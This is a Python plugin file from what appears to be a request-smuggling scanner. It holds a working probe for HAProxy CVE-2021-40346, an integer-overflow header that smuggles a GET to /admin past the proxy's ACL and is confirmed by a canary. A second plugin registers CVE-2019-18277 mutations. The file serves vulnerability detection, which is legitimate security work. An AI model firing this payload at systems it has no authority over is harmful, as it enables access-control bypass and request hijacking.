"""HAProxy request-smuggling plugins."""
from __future__ import annotations

from ..core import RequestSpec
from ..fingerprint import CVEPlugin, register, version_tuple
from ..oracle import run_sticky_canary


def _haproxy_2x_affected(v):
    vt = version_tuple(v)
    if vt is None:
        return True
    return (2, 0) <= vt[:2] <= (2, 5)


def _cve_2021_40346_probe(target, ctx, cfg, baseline):
    # Integer overflow in htx_add_header: `blk->info += (value.len << 8) + name.len`
    # with an 8-bit name length. A 270-byte name "Content-Length0" + 255*"a"
    # wraps (270 % 256 = 14): phase 2 re-reads the first 14 bytes as the name
    # "Content-Length" and the 1 byte at offset 14 ("0") as its value, so HAProxy
    # forwards `content-length: 0` while phase 1 used the real `Content-Length`
    # to frame the body. The backend then sees the body as a fresh request,
    # smuggled past the /admin ACL. (per JFrog write-up)
    over = b"Content-Length0" + b"a" * 255          # exactly 270-byte name
    # Dangling smuggled request (no terminating CRLF): the overflow makes HAProxy
    # forward it with content-length: 0, so the back-end reads it as the start of
    # a new request and waits; the following victim request completes it. The
    # smuggled path is under /admin, which HAProxy's ACL would deny if it parsed
    # it as the outer request -> canary reflection == ACL bypass confirmed.
    smuggled = (f"GET /admin/{ctx.canary} HTTP/1.1\r\n"
                f"Host: {ctx.host}\r\n"
                f"X-Pad: ").encode()
    raw_lines = [
        over + b":",                                  # overflow header, empty value
        b"Content-Length: " + str(len(smuggled)).encode(),
    ]
    primary = RequestSpec(
        method="POST", path="/index.html", host_header=ctx.host,
        raw_header_lines=raw_lines, body=smuggled,
    ).build()
    return run_sticky_canary(target, ctx, primary, cfg, send_victim=True,
                             title="HAProxy CVE-2021-40346 htx overflow / ACL bypass")


register(CVEPlugin(
    cve="CVE-2021-40346",
    product="haproxy",
    title="htx_add_header integer overflow -> request smuggling / ACL bypass",
    affected="HAProxy 2.0-2.5 (fixed 2.0.25/2.2.17/2.3.14/2.4.4)",
    references=[
        "https://nvd.nist.gov/vuln/detail/CVE-2021-40346",
        "https://jfrog.com/blog/critical-vulnerability-in-haproxy-cve-2021-40346-integer-overflow-enables-http-smuggling/",
    ],
    needs_sticky=True,
    probe=_cve_2021_40346_probe,
    version_affected=_haproxy_2x_affected,
))

register(CVEPlugin(
    cve="CVE-2019-18277",
    product="haproxy",
    title="mishandled requests with both TE and CL (bare-LF chunk framing)",
    affected="HAProxy < 2.0.6",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2019-18277"],
    mutation_keys=("le.bare_lf", "te.dup_valid_last"),
    version_affected=lambda v: _haproxy_2x_affected(v) or version_tuple(v) is None,
))
